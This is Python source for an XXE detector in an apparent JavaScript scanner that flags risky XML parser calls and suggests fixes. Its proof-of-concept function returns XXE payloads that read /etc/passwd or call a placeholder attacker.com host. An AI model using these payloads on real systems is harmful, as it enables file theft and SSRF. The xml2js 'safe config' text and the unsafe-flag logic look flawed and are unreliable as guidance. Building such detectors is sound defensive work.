"""
XXE (XML External Entity) Detector.
Detects XML parsers with insecure configurations that allow external entity processing.
Covers 7 XML parsers as promised in CHANGELOG: xml2js, DOMParser, xmldom, sax, expat, libxml, libxmljs
"""

import logging
import re
from typing import List, Any, Dict, Optional
from dataclasses import dataclass

from jsanalyzer.core.finding import Finding, VulnerabilityType, Severity, Location, GateResult
from jsanalyzer.analysis.ast_parser import ASTParser

logger = logging.getLogger(__name__)

# 7 XML parsers as promised in CHANGELOG
XXE_PARSERS = {
    'xml2js': {
        'patterns': [r'xml2js\.parseString', r'new\s+parseString', r'require\([\'"]xml2js[\'"]\)'],
        'unsafe_flags': [],  # xml2js is unsafe by default
        'safe_config': 'xmlParserOption.NO_NETWORK | xmlParserOption.NOENT'
    },
    'DOMParser': {
        'patterns': [r'new\s+DOMParser\(', r'DOMParser\.parseFromString'],
        'unsafe_flags': [],
        'safe_config': 'N/A - DOMParser in browsers is safe by default'
    },
    'xmldom': {
        'patterns': [r'new\s+DOMParser\(', r'require\([\'"]xmldom[\'"]\)'],
        'unsafe_flags': [],
        'safe_config': 'Set entityExpansion to false'
    },
    'sax': {
        'patterns': [r'sax\.createStream', r'sax\.parser', r'require\([\'"]sax[\'"]\)'],
        'unsafe_flags': ['resolveEntities'],
        'safe_config': 'resolveEntities: false'
    },
    'expat': {
        'patterns': [r'expat\.Parser', r'new\s+Parser\(', r'require\([\'"]node-expat[\'"]\)'],
        'unsafe_flags': [],
        'safe_config': 'Disable external entity loading'
    },
    'libxml': {
        'patterns': [r'libxmljs\.parseXml', r'require\([\'"]libxmljs[\'"]\)'],
        'unsafe_flags': ['noent', 'dtdload', 'dtdattr', 'dtdvalid'],
        'safe_config': 'noent: false, dtdload: false, dtdattr: false'
    },
    'libxmljs': {
        'patterns': [r'libxmljs\.parseXml', r'require\([\'"]libxmljs[\'"]\)'],
        'unsafe_flags': ['noent', 'dtdload'],
        'safe_config': 'noent: false, dtdload: false'
    }
}

# User input sources
USER_INPUT_SOURCES = {
    'req.body', 'req.query', 'req.params', 'request.body', 'request.query',
    'params', 'query', 'body', 'input', 'xmlString', 'xmlData'
}

@dataclass
class XXECandidate:
    line: int
    code: str
    parser_type: str
    has_user_input: bool
    unsafe_config: bool
    confidence: float


class XXEDetector:
    """
    Detects XML External Entity (XXE) injection vulnerabilities.
    Covers 7 XML parsers: xml2js, DOMParser, xmldom, sax, expat, libxml, libxmljs
    """

    def __init__(self):
        self.parser = ASTParser()
        self.source_code = ""

    def detect(self, parsed_file: Any) -> List[Finding]:
        """Detect XXE vulnerabilities."""
        if hasattr(parsed_file, 'content'):
            self.source_code = parsed_file.content
            file_path = getattr(parsed_file, 'file_path', 'unknown')
            if hasattr(parsed_file, 'url'):
                file_path = parsed_file.url
            ast = parsed_file.ast if hasattr(parsed_file, 'ast') else self.parser.parse(self.source_code)
        else:
            self.source_code = str(parsed_file)
            file_path = "unknown"
            ast = self.parser.parse(self.source_code)

        findings: List[Finding] = []

        if not ast:
            return findings

        # Find XML parser usage
        candidates = self._find_xml_parsers(ast)

        for candidate in candidates:
            finding = self._create_finding(candidate, file_path)
            # Apply gates
            finding = self._gate1_ast_pattern(finding, candidate)
            finding = self._gate2_context_check(finding, candidate)
            finding = self._gate3_exploitability(finding, candidate)
            findings.append(finding)

        return findings

    def _find_xml_parsers(self, ast: Any) -> List[XXECandidate]:
        """Find XML parser instantiation and configuration."""
        candidates = []

        # Handle Tree-sitter Tree object
        if hasattr(ast, 'root_node'):
            ast = ast.root_node

        lines = self.source_code.split('\n')

        def visitor(node):
            if not node:
                return

            # Get node type
            node_type = None
            if hasattr(node, 'type'):
                val = node.type
                node_type = val() if callable(val) else val
            elif isinstance(node, dict) and 'type' in node:
                node_type = node['type']

            # Look for function calls
            if node_type in ['call_expression', 'CallExpression', 'new_expression', 'NewExpression']:
                candidate = self._analyze_parser_call(node, lines)
                if candidate:
                    candidates.append(candidate)

            # Recursively visit children
            if hasattr(node, 'children'):
                for child in node.children:
                    visitor(child)
            elif isinstance(node, dict) and 'body' in node:
                body = node['body']
                if isinstance(body, list):
                    for child in body:
                        visitor(child)
                else:
                    visitor(body)

        visitor(ast)
        return candidates

    def _analyze_parser_call(self, node, lines: List[str]) -> Optional[XXECandidate]:
        """Analyze a function/constructor call to see if it's an XML parser."""
        # Get code snippet
        line_num = self._get_line_number(node)
        if line_num >= len(lines):
            return None

        code = lines[line_num] if line_num < len(lines) else ""

        # Check if this matches any known parser
        for parser_name, parser_info in XXE_PARSERS.items():
            for pattern in parser_info['patterns']:
                if re.search(pattern, code, re.IGNORECASE):
                    # Found a parser!
                    has_user_input = self._has_user_input(code, lines, line_num)
                    unsafe_config = self._is_unsafe_config(code, parser_info)

                    confidence = 0.5  # base
                    if unsafe_config:
                        confidence += 0.3
                    if has_user_input:
                        confidence += 0.2

                    return XXECandidate(
                        line=line_num + 1,
                        code=code.strip(),
                        parser_type=parser_name,
                        has_user_input=has_user_input,
                        unsafe_config=unsafe_config,
                        confidence=confidence
                    )
        return None

    def _get_line_number(self, node) -> int:
        """Extract line number from AST node."""
        # Tree-sitter
        if hasattr(node, 'start_point'):
            return node.start_point[0]
        # Esprima
        elif hasattr(node, 'loc') and node.loc:
            return node.loc.start.line - 1
        # Dict
        elif isinstance(node, dict):
            if 'loc' in node and node['loc']:
                return node['loc']['start']['line'] - 1
        return 0

    def _has_user_input(self, code: str, lines: List[str], line_num: int) -> bool:
        """Check if XML data comes from user input."""
        # Check current line
        for source in USER_INPUT_SOURCES:
            if source in code:
                return True

        # Check previous few lines (up to 5)
        for i in range(max(0, line_num - 5), line_num):
            if i < len(lines):
                for source in USER_INPUT_SOURCES:
                    if source in lines[i]:
                        return True

        return False

    def _is_unsafe_config(self, code: str, parser_info: Dict) -> bool:
        """Check if parser configuration is unsafe."""
        # If there are no known unsafe flags, it's unsafe by default
        if not parser_info['unsafe_flags']:
            # Check if safe config is present
            safe_config = parser_info.get('safe_config', '')
            if safe_config and 'N/A' not in safe_config:
                # Look for safe configuration
                if 'false' in code or 'NO_NETWORK' in code or 'NOENT' in code:
                    return False  # Has safe config
            return True  # Unsafe by default

        # Check for unsafe flags
        for flag in parser_info['unsafe_flags']:
            if flag in code and 'true' in code:
                return True

        # If we don't see explicit safe configuration, assume unsafe
        return True

    def _create_finding(self, candidate: XXECandidate, file_path: str) -> Finding:
        """Create a Finding from candidate."""
        title = f"XXE Vulnerability: Unsafe {candidate.parser_type} Configuration"

        description = (
            f"XML parser '{candidate.parser_type}' at line {candidate.line} may be vulnerable to "
            f"XML External Entity (XXE) injection. "
        )

        if candidate.has_user_input:
            description += "The parser processes user-controlled XML data. "

        if candidate.unsafe_config:
            description += (
                f"The parser configuration appears unsafe. "
                f"Recommended: {XXE_PARSERS[candidate.parser_type]['safe_config']}"
            )

        remediation = (
            f"Disable external entity processing in {candidate.parser_type}:\n"
            f"{XXE_PARSERS[candidate.parser_type]['safe_config']}\n\n"
            f"Example safe configuration:\n"
        )

        if candidate.parser_type == 'xml2js':
            remediation += "xml2js.parseString(xml, { strict: true }, callback);"
        elif candidate.parser_type == 'sax':
            remediation += "sax.parser(false, { resolveEntities: false });"
        elif candidate.parser_type in ['libxml', 'libxmljs']:
            remediation += "libxmljs.parseXml(xml, { noent: false, dtdload: false });"

        finding = Finding(
            vulnerability_type=VulnerabilityType.XXE,
            title=title,
            description=description,
            severity=Severity.HIGH if candidate.has_user_input else Severity.MEDIUM,
            source_url=file_path,
            location=Location(
                file_path=file_path,
                line_start=candidate.line,
                line_end=candidate.line,
                code_snippet=candidate.code
            ),
            remediation=remediation,
            references=[
                "https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing",
                "https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html",
                f"https://github.com/OWASP/CheatSheetSeries/blob/master/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.md"
            ],
            metadata={
                'parser_type': candidate.parser_type,
                'has_user_input': candidate.has_user_input,
                'unsafe_config': candidate.unsafe_config
            }
        )

        return finding

    def _gate1_ast_pattern(self, finding: Finding, candidate: XXECandidate) -> Finding:
        """Gate 1: AST Pattern Detection."""
        score = 0.7  # Base score for detecting parser

        if candidate.unsafe_config:
            score += 0.2

        finding.ast_score = min(score, 1.0)
        finding.add_gate_result(GateResult(
            gate_name="Gate 1: AST Pattern",
            passed=True,
            score=finding.ast_score,
            details=f"Detected {candidate.parser_type} XML parser usage",
            evidence={'parser': candidate.parser_type, 'unsafe_config': candidate.unsafe_config}
        ))

        return finding

    def _gate2_context_check(self, finding: Finding, candidate: XXECandidate) -> Finding:
        """Gate 2: Context Validation."""
        score = 0.5  # Base

        if candidate.has_user_input:
            score += 0.4  # User input significantly increases risk

        finding.context_score = min(score, 1.0)
        finding.add_gate_result(GateResult(
            gate_name="Gate 2: Context Check",
            passed=True,
            score=finding.context_score,
            details="Analyzed data flow to parser",
            evidence={'has_user_input': candidate.has_user_input}
        ))

        return finding

    def _gate3_exploitability(self, finding: Finding, candidate: XXECandidate) -> Finding:
        """Gate 3: Exploitability Assessment."""
        score = 0.6  # Base

        if candidate.has_user_input and candidate.unsafe_config:
            score = 1.0  # Highly exploitable

        finding.exploit_score = score
        finding.add_gate_result(GateResult(
            gate_name="Gate 3: Exploitability",
            passed=True,
            score=score,
            details="Assessed exploitability based on configuration and data flow",
            evidence={
                'user_controlled': candidate.has_user_input,
                'unsafe_config': candidate.unsafe_config
            }
        ))

        # Generate POC if exploitable
        if score >= 0.8:
            finding.poc = self._generate_poc(candidate)
            finding.poc_steps = [
                f"1. Identify the vulnerable {candidate.parser_type} parser",
                "2. Craft malicious XML with external entity",
                "3. Submit XML to the application",
                "4. Observe sensitive file disclosure or SSRF"
            ]

        return finding

    def _generate_poc(self, candidate: XXECandidate) -> str:
        """Generate proof-of-concept XXE payload."""
        return """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>

<!-- Alternative SSRF payload -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/xxe">
]>
<root>&xxe;</root>"""
